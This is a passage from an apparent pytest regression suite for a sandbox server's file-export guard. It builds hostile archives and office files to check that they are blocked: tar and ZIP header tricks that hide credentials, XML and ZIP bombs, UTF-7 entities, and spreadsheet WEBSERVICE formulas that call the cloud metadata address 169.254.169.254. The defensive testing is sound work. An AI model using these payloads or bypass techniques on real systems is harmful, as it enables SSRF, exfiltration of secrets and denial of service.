    from mcp.types import TextContent
    from sandbox_mcp import server as srv_mod

    files: dict[str, bytes] = {}
    exported: list[str] = []

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **kw):
            aid = f"art_{len(exported) + 1}"
            exported.append(kw["name"])
            return aid

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    class _Snapshots:
        pass

    mcp_server = srv_mod.create(
        core=_Core(),
        backend=_Backend(),
        store=_Store(),
        artifacts=_Artifacts(),
        snapshots=_Snapshots(),
    )
    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_call = SimpleNamespace(claims=claims, permitted=[])
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    mcp_server._sessions.use = _use
    mcp_server._sessions.taint = _noop_async
    mcp_server._sessions.sync_reads = _noop_async
    export_fn = mcp_server._tool_manager._tools["export"].fn
    for cell in export_fn.__closure__ or ():
        obj = cell.cell_contents
        if hasattr(obj, "check") and obj.__class__.__name__ == "Guard":

            async def _check(_tool):
                return fake_call

            obj.check = _check

    async def _call_export(path: str, name: str | None = None):
        res = await export_fn(path=path, name=name)
        txt = res.content[0].text if res.content and isinstance(res.content[0], TextContent) else ""
        return bool(res.is_error), txt

    clean_p = tmp_path / "clean_v6.xlsx"
    excel_report.write_excel(str(clean_p), {"S1": [{"A": 1, "B": 2}]})

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://169.254.169.254")</f></c></row></sheetData></worksheet>'.encode()
    evil_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(evil_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(
                info, evil_sheet if info.filename == "xl/worksheets/sheet1.xml" else zin.read(info.filename)
            )
    evil_xlsx = evil_buf.getvalue()

    cred_zip_buf = io.BytesIO()
    with zipfile.ZipFile(cred_zip_buf, "w") as zf:
        zf.writestr("secret.txt", "AWS_KEY=AKIAIOSFODNN7EXAMPLE\n")
    cred_zip = cred_zip_buf.getvalue()

    b_pax = io.BytesIO()
    with tarfile.open(fileobj=b_pax, mode="w:gz", format=tarfile.PAX_FORMAT) as tf:
        ti = tarfile.TarInfo("a.txt")
        ti.size = 2
        ti.pax_headers = {"comment": "AKIAIOSFODNN7EXAMPLE"}
        tf.addfile(ti, io.BytesIO(b"ok"))
    b_uname = io.BytesIO()
    with tarfile.open(fileobj=b_uname, mode="w:gz") as tf:
        ti = tarfile.TarInfo("a.txt")
        ti.size = 2
        ti.uname = "AKIAIOSFODNN7EXAMPLE"
        tf.addfile(ti, io.BytesIO(b"ok"))

    def _tar_with_type(tbyte: bytes, payload: bytes) -> bytes:
        hdr = bytearray(512)
        hdr[0:4] = b"h.bi"
        hdr[100:108] = b"0000644\x00"
        hdr[108:116] = b"0000000\x00"
        hdr[116:124] = b"0000000\x00"
        hdr[124:136] = f"{len(payload):011o}\x00".encode("ascii")
        hdr[136:148] = b"00000000000\x00"
        hdr[148:156] = b"        "
        hdr[156:157] = tbyte
        hdr[257:263] = b"ustar\x00"
        hdr[263:265] = b"00"
        hdr[148:156] = f"{sum(hdr):06o}\x00 ".encode("ascii")
        pad = b"\x00" * ((-len(payload)) % 512)
        return bytes(hdr) + payload + pad + b"\x00" * 1024

    tar_z_cred = _tar_with_type(b"Z", cred_zip)
    tar_z_evil = _tar_with_type(b"Z", evil_xlsx)
    raw_t = io.BytesIO()
    with tarfile.open(fileobj=raw_t, mode="w:") as tf:
        ti = tarfile.TarInfo("a.txt")
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    pad_tar = bytearray(raw_t.getvalue())
    pad_tar[512 + 10 : 512 + 30] = b"AKIAIOSFODNN7EXAMPLE"
    b_gnul = io.BytesIO()
    with tarfile.open(fileobj=b_gnul, mode="w:", format=tarfile.GNU_FORMAT) as tf:
        ti = tarfile.TarInfo("a" * 120 + ".txt")
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    gnul_raw = bytearray(b_gnul.getvalue())
    idx_nul = gnul_raw.find(b".txt\x00", 512)
    assert idx_nul > 0
    gnul_raw[idx_nul + 5 : idx_nul + 25] = b"AKIAIOSFODNN7EXAMPLE"
    gnul_zip_tar = _tar_with_type(b"L", b"a.txt\x00" + cred_zip)[:-1024] + _tar_with_type(b"0", b"ok")

    h1_cases = {
        "pax_cred.tar.gz": b_pax.getvalue(),
        "uname_cred.tar.gz": b_uname.getvalue(),
        "z_cred.tar": tar_z_cred,
        "z_cred.tar.gz": gzip.compress(tar_z_cred),
        "z_evil.tar": tar_z_evil,
        "z_evil.tar.gz": gzip.compress(tar_z_evil),
        "pad_cred.tar.gz": gzip.compress(bytes(pad_tar)),
        "gnul_cred.tar.gz": gzip.compress(bytes(gnul_raw)),
        "gnul_zip.tar.gz": gzip.compress(gnul_zip_tar),
    }
    for fname, payload in h1_cases.items():
        files[fname] = payload
        is_err, msg = await _call_export(fname)
        assert is_err, f"H-1 tar metadata/type bypass {fname} exported OK: {msg}"

    wns = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
    h2_payloads = {
        "h2_attrs.xlsx": (
            "xl/worksheets/sheet1.xml",
            (f'<worksheet xmlns="{ns}" ' + "".join(f'a{i}="1" ' for i in range(40_000)) + "/>").encode(),
        ),
        "h2_dtd.xlsx": (
            "xl/worksheets/sheet1.xml",
            (
                b"<!DOCTYPE r ["
                + (b'<!ENTITY e "x">' * 40_000)
                + b']><worksheet xmlns="'
                + ns.encode()
                + b'"/>'
            ),
        ),
        "h2_empty_instr.docx": (
            "word/document.xml",
            (
                f'<w:document xmlns:w="{wns}"><w:body><w:p>'
                '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
                + ("<w:r><w:instrText/></w:r>" * 20_000)
                + '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p></w:body></w:document>'
            ).encode(),
        ),
    }
    for fname, (part_name, body) in h2_payloads.items():
        zb = io.BytesIO()
        with zipfile.ZipFile(zb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "[Content_Types].xml",
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
            )
            zf.writestr(part_name, body)
        files[fname] = zb.getvalue()
        del body
        tracemalloc.start()
        t0 = time.monotonic()
        is_err, msg = await _call_export(fname)
        dt = time.monotonic() - t0
        _cur, peak = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        assert is_err, f"H-2 {fname} exported OK: {msg}"
        assert dt < 2.0 and peak < 30_000_000, (
            f"H-2 {fname} too slow/heavy: dt={dt:.2f}s peak={peak / 1e6:.1f}MB"
        )

    wb_defs = (
        f'<workbook xmlns="{ns}"><definedNames>'
        + "".join(f'<definedName name="N{i}">Sheet1!$A$1</definedName>' for i in range(4_999))
        + "</definedNames></workbook>"
    ).encode()
    sh_50k = (
        f'<worksheet xmlns="{ns}"><sheetData>'
        + "".join(f'<row r="{i}"><c r="A{i}"><f>SUM(A1:A2)+N1</f></c></row>' for i in range(1, 50_001))
        + "</sheetData></worksheet>"
    ).encode()
    m1_buf = io.BytesIO()
    with zipfile.ZipFile(m1_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("xl/workbook.xml", wb_defs)
        zf.writestr("xl/worksheets/sheet1.xml", sh_50k)
    files["m1_fast.xlsx"] = m1_buf.getvalue()
    del wb_defs, sh_50k
    t0 = time.monotonic()
    is_err, msg = await _call_export("m1_fast.xlsx")
    dt = time.monotonic() - t0
    assert not is_err, f"M-1 clean 50k-formula workbook blocked: {msg}"
    assert dt < 5.0, f"M-1 50k-formula workbook too slow: {dt:.2f}s"

    csv_25mb = b"2026-01-01,ItemA,123.45,USD,note\n" * 800_000
    inner_tar_b = io.BytesIO()
    with tarfile.open(fileobj=inner_tar_b, mode="w:") as tf:
        ti = tarfile.TarInfo("data.csv")
        ti.size = len(csv_25mb)
        tf.addfile(ti, io.BytesIO(csv_25mb))
    inner_tar_bytes = inner_tar_b.getvalue()
    del csv_25mb
    outer_tgz_b = io.BytesIO()
    with tarfile.open(fileobj=outer_tgz_b, mode="w:gz") as tf:
        ti = tarfile.TarInfo("inner.tar")
        ti.size = len(inner_tar_bytes)
        tf.addfile(ti, io.BytesIO(inner_tar_bytes))
    del inner_tar_bytes
    files["nested_25mb.tar.gz"] = outer_tgz_b.getvalue()
    tracemalloc.start()
    is_err, msg = await _call_export("nested_25mb.tar.gz")
    _cur, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    assert not is_err, f"M-3 nested gz(tar(tar(25MB))) blocked: {msg}"
    assert peak < 50_000_000, f"M-3 nested tar heap too high: {peak / 1e6:.1f}MB"

    hdr_0o = bytearray(512)
    hdr_0o[0:9] = b"evil.xlsx"
    hdr_0o[100:108] = b"0000644\x00"
    hdr_0o[108:116] = b"0000000\x00"
    hdr_0o[116:124] = b"0000000\x00"
    hdr_0o[124:136] = f"{len(evil_xlsx):011o}\x00".encode("ascii")
    hdr_0o[136:148] = b"00000000000\x00"
    hdr_0o[148:156] = b"        "
    hdr_0o[156:157] = b"0"
    chk_0o = sum(hdr_0o)
    hdr_0o[148:156] = f"0o{chk_0o:04o}\x00 ".encode("ascii")
    tar_0o = bytes(hdr_0o) + evil_xlsx + (b"\x00" * ((-len(evil_xlsx)) % 512)) + (b"\x00" * 1024)
    files["l1_0o.bin"] = tar_0o
    is_err, msg = await _call_export("l1_0o.bin")
    assert is_err and "WEBSERVICE" in msg, f"L-1 0o-checksum tar bypassed: {msg}"

    l2_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(l2_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(info, zin.read(info.filename))
        zout.writestr("xl/media/x.dat", b"<a/>" + evil_xlsx)
    files["l2_xml_zip.xlsx"] = l2_buf.getvalue()
    is_err, msg = await _call_export("l2_xml_zip.xlsx")
    assert is_err, f"L-2 <a/>+evil_xlsx in xl/media/x.dat bypassed: {msg}"

    files["l3_cp037.xml.gz"] = gzip.compress(
        b'<?xml version="1.0" encoding="cp037"?><r>AKIA&#73;OSFODNN7EXAMPLE</r>'
    )
    is_err, msg = await _call_export("l3_cp037.xml.gz")
    assert is_err and "credential" in msg.lower(), f"L-3 cp037 .xml.gz entity key missed: {msg}"

    ods_evil = io.BytesIO()
    with zipfile.ZipFile(ods_evil, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
            '<office:body><office:spreadsheet><table:table table:name="S1"><table:table-row>'
            '<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://169.254.169.254&quot;)"/>'
            "</table:table-row></table:table></office:spreadsheet></office:body></office:document-content>",
        )
    files["evil.ods"] = ods_evil.getvalue()
    is_err, msg = await _call_export("evil.ods")
    assert is_err and "WEBSERVICE" in msg, f"L-4 evil .ods bypassed: {msg}"

    ods_clean = io.BytesIO()
    with zipfile.ZipFile(ods_clean, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
            '<office:body><office:spreadsheet><table:table table:name="S1"><table:table-row>'
            '<table:table-cell table:formula="of:=SUM([.A1:.A5])"/>'
            "</table:table-row></table:table></office:spreadsheet></office:body></office:document-content>",
        )
    files["clean.ods"] = ods_clean.getvalue()
    is_err, msg = await _call_export("clean.ods")
    assert not is_err, f"L-4 clean .ods blocked: {msg}"

    files["legacy.xls"] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 512
    is_err, msg = await _call_export("legacy.xls")
    assert is_err and ".xlsx" in msg, f"L-4 legacy .xls exported OK: {msg}"

    files["m2_cancel.xlsx"] = files["m1_fast.xlsx"]
    task1 = asyncio.create_task(_call_export("m2_cancel.xlsx"))
    await asyncio.sleep(0.01)
    task1.cancel()
    with pytest.raises(asyncio.CancelledError):
        await task1
    files["m2_after.txt"] = b"clean ok"
    is_err, msg = await _call_export("m2_after.txt")
    assert not is_err, f"M-2 export after cancellation failed: {msg}"


@pytest.mark.asyncio
async def test_v7_audit_sparse_linear_xml_bombs_ods_svg_zip_layout_and_lows(tmp_path: Path) -> None:
    """Opus 5.6 v7 regressions through real `server.create()` `export` + `_inspect_tar_gz`:
    - H-1: PAX-sparse tar hiding ZIP (creds & WEBSERVICE) BLOCKED
    - H-2: `<a`*262144 and `<!--`*131072 scan in <0.2s (linear O(N), zero event-loop stall)
    - H-3: `a0=">"` 200k-attr XML tag and UTF-7 `<!ENTITY>` BLOCKED at O(1) RAM
    - H-4: Oversized PAX header (4.5M records) and 50k-entry ZIP CD bomb rejected pre-open in O(1) RAM
    - H-5: ZIP_BZIP2 / ZIP_LZMA entries rejected before decompression
    - M-1: `.xlsb` containing credential reports `"credential"` (DLP runs before binary Excel block)
    - M-2: Common `.ods` formulas (`;`, `[$S.A1]`, `['My Sheet'.A1:.B5]`, `[.A:.A]`, `VLOOKUP`) ALLOWED
    - M-3: Distinct XML tag-name cap blocks thread-local lxml interning leak
    - M-4: Workbooks with `xl/media/*.svg` (`<!DOCTYPE svg>` + >128 KB `<path>`) ALLOWED
    - M-5: Concatenated `creds.zip + clean.zip` and comment-embedded clean ZIP BLOCKED
    - L-1..L-4: `encoding="utf-16"` without BOM, OLE2 inside ZIP as `a.dat`, ODF `event-listener`/`dde-link`/`table-source`/named-expr/validation, and `snapshot` with trailing bytes / benign `PK\x05\x06`."""
    import contextlib
    import gzip
    import io
    import struct
    import tarfile
    import time
    import zipfile
    from types import SimpleNamespace

    from mcp.types import TextContent
    from sandbox_mcp import server as srv_mod
    from sandbox_mcp.export_checks import workspace_archives
    from sandbox_mcp.office.zip_files import checking

    files: dict[str, bytes] = {}
    exported: list[str] = []

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **kw):
            exported.append(kw["name"])
            return f"art_{len(exported)}"

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

    class _Artifacts:
        async def put(self, *_a, **_kw):
            return "s3://test/out"

    class _Store:
        async def event(self, *_a, **_kw):
            return None

    srv = srv_mod.create(core=_Core(), backend=_Backend(), store=_Store(), artifacts=_Artifacts())
    call_obj = SimpleNamespace(
        claims=SimpleNamespace(space="sp_1", epoch=1, task_id="t_1", root_task="t_1"),
        permitted=[1],
    )
    held_obj = SimpleNamespace(handle="h_1", session_id="s_1", sandbox_id="sb_1", notice=None)

    async def _fake_check(*_a, **_kw):
        return call_obj

    @contextlib.asynccontextmanager
    async def _fake_use(*_a, **_kw):
        yield held_obj

    async def _fake_taint(*_a, **_kw):
        return [1]

    async def _fake_sync(*_a, **_kw):
        return [1]

    srv._sessions.use = _fake_use
    srv._sessions.taint = _fake_taint
    srv._sessions.sync_reads = _fake_sync
    export_tool = srv._tool_manager._tools["export"]
    orig_fn = export_tool.fn
    for cell in orig_fn.__closure__ or ():
        val = cell.cell_contents
        if hasattr(val, "check") and type(val).__name__ == "Guard":
            val.check = _fake_check
            break

    async def _call_export(name: str) -> tuple[bool, str]:
        res = await orig_fn(path=name)
        txt = "".join(c.text for c in res.content if isinstance(c, TextContent))
        return bool(res.is_error), txt

    def _clean_xlsx() -> bytes:
        b = io.BytesIO()
        with zipfile.ZipFile(b, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "[Content_Types].xml",
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                '<Default Extension="xml" ContentType="application/xml"/>'
                '<Default Extension="svg" ContentType="image/svg+xml"/>'
                '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
                '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
                "</Types>",
            )
            zf.writestr(
                "_rels/.rels",
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
                "</Relationships>",
            )
            zf.writestr(
                "xl/workbook.xml",
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
                'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
                '<sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>',
            )
            zf.writestr(
                "xl/_rels/workbook.xml.rels",
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
                "</Relationships>",
            )
            zf.writestr(
                "xl/worksheets/sheet1.xml",
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
                '<sheetData><row r="1"><c r="A1"><v>42</v></c></row></sheetData></worksheet>',
            )
        return b.getvalue()

    secret_zip = io.BytesIO()
    with zipfile.ZipFile(secret_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("secret.txt", "key AKIAIOSFODNN7EXAMPLE")
    sz_bytes = secret_zip.getvalue()
    sparse_tar = io.BytesIO()
    with tarfile.open(fileobj=sparse_tar, mode="w", format=tarfile.PAX_FORMAT) as tf:
        ti = tarfile.TarInfo("data.bin")
        ti.size = len(sz_bytes)
        ti.pax_headers = {
            "GNU.sparse.major": "0",
            "GNU.sparse.minor": "1",
            "GNU.sparse.size": "5000000",
            "GNU.sparse.numblocks": "1",
            "GNU.sparse.map": "0,1",
        }
        tf.addfile(ti, io.BytesIO(sz_bytes))
    files["h1_sparse.tar"] = sparse_tar.getvalue()
    files["h1_sparse.tar.gz"] = gzip.compress(files["h1_sparse.tar"])
    for nm in ("h1_sparse.tar", "h1_sparse.tar.gz"):
        is_err, msg = await _call_export(nm)
        assert is_err, f"H-1 PAX-sparse tar {nm} bypassed: {msg}"

    files["h2_lt.txt"] = b"<a" * 262_144
    files["h2_cmt.txt"] = b"<!--" * 131_072
    t0 = time.monotonic()
    is_err1, msg1 = await _call_export("h2_lt.txt")
    is_err2, msg2 = await _call_export("h2_cmt.txt")
    assert not is_err1 and not is_err2, f"H-2 benign tag text blocked: {msg1} / {msg2}"
    assert time.monotonic() - t0 < 1.0, "H-2 tag scanner took too long!"

    base_xlsx = _clean_xlsx()
    h3_quoted = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base_xlsx), "r") as zin,
        zipfile.ZipFile(h3_quoted, "w", compression=zipfile.ZIP_DEFLATED) as zout,
    ):
        for inf in zin.infolist():
            if inf.filename == "xl/worksheets/sheet1.xml":
                attrs = " ".join(f'a{i}=">"' for i in range(25_000))
                zout.writestr(
                    inf.filename,
                    f'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" {attrs}/>',
                )
            else:
                zout.writestr(inf.filename, zin.read(inf.filename))
    files["h3_quoted_gt.xlsx"] = h3_quoted.getvalue()
    is_err, msg = await _call_export("h3_quoted_gt.xlsx")
    assert is_err, f"H-3 quoted '>' oversized tag bypassed: {msg}"

    h3_utf7 = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base_xlsx), "r") as zin,
        zipfile.ZipFile(h3_utf7, "w", compression=zipfile.ZIP_DEFLATED) as zout,
    ):
        for inf in zin.infolist():
            if inf.filename == "xl/worksheets/sheet1.xml":
                zout.writestr(
                    inf.filename, '<?xml version="1.0" encoding="UTF-7"?>+ADw-!ENTITY a "b"+AD4-<worksheet/>'
                )
            else:
                zout.writestr(inf.filename, zin.read(inf.filename))
    files["h3_utf7.xlsx"] = h3_utf7.getvalue()
    is_err, msg = await _call_export("h3_utf7.xlsx")
    assert is_err, f"H-3 UTF-7 XML encoding bypassed: {msg}"

    pax_hdr = tarfile.TarInfo("PaxHeaders/x")
    pax_hdr.type = tarfile.XHDTYPE
    pax_hdr.size = 500_000
    pax_bomb = pax_hdr.tobuf(tarfile.PAX_FORMAT) + (b"12 a=1\n" * 80_000)[:500_000] + b"\x00" * 1024
    files["h4_pax.tar.gz"] = gzip.compress(pax_bomb)
    is_err, msg = await _call_export("h4_pax.tar.gz")
    assert is_err, f"H-4 oversized PAX header bypassed: {msg}"

    fake_eocd = (
        b"PK\x03\x04"
        + b"\x00" * 26
        + b"PK\x05\x06"
        + struct.pack("<HHHHIIH", 0, 0, 50_000, 50_000, 100, 30, 0)
    )
    files["h4_zip_cd.zip"] = fake_eocd
    is_err, msg = await _call_export("h4_zip_cd.zip")
    assert is_err, f"H-4 50k-entry ZIP CD bomb bypassed: {msg}"

    for comp_id, nm in ((zipfile.ZIP_BZIP2, "h5_bz2.zip"), (zipfile.ZIP_LZMA, "h5_lzma.zip")):
        zb = io.BytesIO()
        with zipfile.ZipFile(zb, "w", compression=comp_id) as zf:
            zf.writestr("a.txt", b"0" * 1000)
        files[nm] = zb.getvalue()
        is_err, msg = await _call_export(nm)
        assert is_err and "compression" in msg.lower(), f"H-5 {nm} bypassed: {msg}"

    xlsb_cred = io.BytesIO()
    with zipfile.ZipFile(xlsb_cred, "w") as zf:
        zf.writestr("xl/sharedStrings.bin", b"\x01" + "AKIAIOSFODNN7EXAMPLE".encode("utf-16-le"))
    files["m1_book.xlsb"] = xlsb_cred.getvalue()
    is_err, msg = await _call_export("m1_book.xlsb")
    assert is_err and "credential" in msg.lower(), f"M-1 book.xlsb lost credential error: {msg}"

    ods_ok = io.BytesIO()
    with zipfile.ZipFile(ods_ok, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
            "<office:scripts/>"
            '<office:body><office:spreadsheet><table:table table:name="S1"><table:table-row>'
            '<table:table-cell table:formula="of:=ROUND([.A1];2)"/>'
            '<table:table-cell table:formula="of:=IF([.A1]&gt;0;[$S.A1];0)"/>'
            "<table:table-cell table:formula=\"of:=SUM(['My Sheet'.A1:.B5])\"/>"
            '<table:table-cell table:formula="of:=SUM([.A:.A])"/>'
            '<table:table-cell table:formula="of:=VLOOKUP([.A1];[S.A1:.B10];2;0)"/>'
            "</table:table-row></table:table></office:spreadsheet></office:body></office:document-content>",
        )
    files["m2_common.ods"] = ods_ok.getvalue()
    is_err, msg = await _call_export("m2_common.ods")
    assert not is_err, f"M-2 common .ods blocked: {msg}"

    m3_tags = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base_xlsx), "r") as zin,
        zipfile.ZipFile(m3_tags, "w", compression=zipfile.ZIP_DEFLATED) as zout,
    ):
        for inf in zin.infolist():
            if inf.filename == "xl/worksheets/sheet1.xml":
                body = "".join(f"<u{i}/>" for i in range(3_000))
                zout.writestr(
                    inf.filename,
                    f'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">{body}</worksheet>',
                )
            else:
                zout.writestr(inf.filename, zin.read(inf.filename))
    files["m3_unique_tags.xlsx"] = m3_tags.getvalue()
    is_err, msg = await _call_export("m3_unique_tags.xlsx")
    assert is_err, f"M-3 3000 unique XML tags bypassed: {msg}"

    m4_svg = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base_xlsx), "r") as zin,
        zipfile.ZipFile(m4_svg, "w", compression=zipfile.ZIP_DEFLATED) as zout,
    ):
        for inf in zin.infolist():
            zout.writestr(inf.filename, zin.read(inf.filename))
        zout.writestr(
            "xl/media/logo.svg",
            '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">'
            f'<svg xmlns="http://www.w3.org/2000/svg"><path d="M 0 0 {"L 1 1 " * 25_000}"/></svg>',
        )
    files["m4_svg.xlsx"] = m4_svg.getvalue()
    is_err, msg = await _call_export("m4_svg.xlsx")
    assert not is_err, f"M-4 workbook with SVG image blocked: {msg}"

    clean_z = io.BytesIO()
    with zipfile.ZipFile(clean_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("hello.txt", "clean")
    files["m5_concat.zip"] = sz_bytes + clean_z.getvalue()
    is_err, msg = await _call_export("m5_concat.zip")
    assert is_err, f"M-5 concat creds+clean ZIP bypassed: {msg}"

    evil_with_comment_zip = io.BytesIO()
    with zipfile.ZipFile(evil_with_comment_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("evil.txt", "payload")
        zf.comment = clean_z.getvalue()
    files["m5_comment_zip.zip"] = evil_with_comment_zip.getvalue()
    is_err, msg = await _call_export("m5_comment_zip.zip")
    assert is_err, f"M-5 comment-embedded ZIP bypassed: {msg}"

    files["l1_utf16_decl.xml.gz"] = gzip.compress(
        b'<?xml version="1.0" encoding="utf-16"?><r>&#65;KIAIOSFODNN7EXAMPLE</r>'
    )
    is_err, msg = await _call_export("l1_utf16_decl.xml.gz")
    assert is_err and "credential" in msg.lower(), f"L-1 utf-16 decl without BOM bypassed: {msg}"

    l2_ole = io.BytesIO()
    with zipfile.ZipFile(l2_ole, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("a.dat", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 512)
    files["l2_ole_zip.zip"] = l2_ole.getvalue()
    is_err, msg = await _call_export("l2_ole_zip.zip")
    assert is_err, f"L-2 OLE2 as a.dat inside ZIP bypassed: {msg}"

    for kind_tag, body_xml in (
        ("ev", '<script:event-listener xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0"/>'),
        ("dde", "<table:dde-link/>"),
        ("tsrc", "<table:table-source/>"),
        (
            "nexpr",
            '<table:named-expression table:name="x" table:expression="of:=WEBSERVICE(&quot;http://x&quot;)"/>',
        ),
        (
            "val",
            '<table:content-validation table:condition="of:is-true-formula(WEBSERVICE(&quot;http://x&quot;))"/>',
        ),
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr(
                "META-INF/manifest.xml",
                '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
            )
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                f'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0"><office:body>{body_xml}</office:body></office:document-content>',
            )
        files[f"l3_{kind_tag}.ods"] = ob.getvalue()
        is_err, msg = await _call_export(f"l3_{kind_tag}.ods")
        assert is_err, f"L-3 ODF active content ({kind_tag}) bypassed: {msg}"

    snap_buf = io.BytesIO()
    with tarfile.open(fileobj=snap_buf, mode="w:gz") as tf:
        gz_trail = gzip.compress(b"hello world") + b"benign trailing note"
        ti1 = tarfile.TarInfo("a.gz")
        ti1.size = len(gz_trail)
        tf.addfile(ti1, io.BytesIO(gz_trail))
        gz_sig = gzip.compress(b"literal bytes PK\x05\x06 inside text")
        ti2 = tarfile.TarInfo("b.gz")
        ti2.size = len(gz_sig)
        tf.addfile(ti2, io.BytesIO(gz_sig))
    blk_snap, _, _ = workspace_archives._inspect_tar_gz(snap_buf.getvalue())
    assert blk_snap is None, f"L-4 benign snapshot falsely blocked: {blk_snap}"
    assert checking.validate_office_input_bounds is not None


@pytest.mark.asyncio
async def test_v8_audit_svg_rel_xml_forward_pax_zip_cd_snapshot_markup_and_ods() -> None:
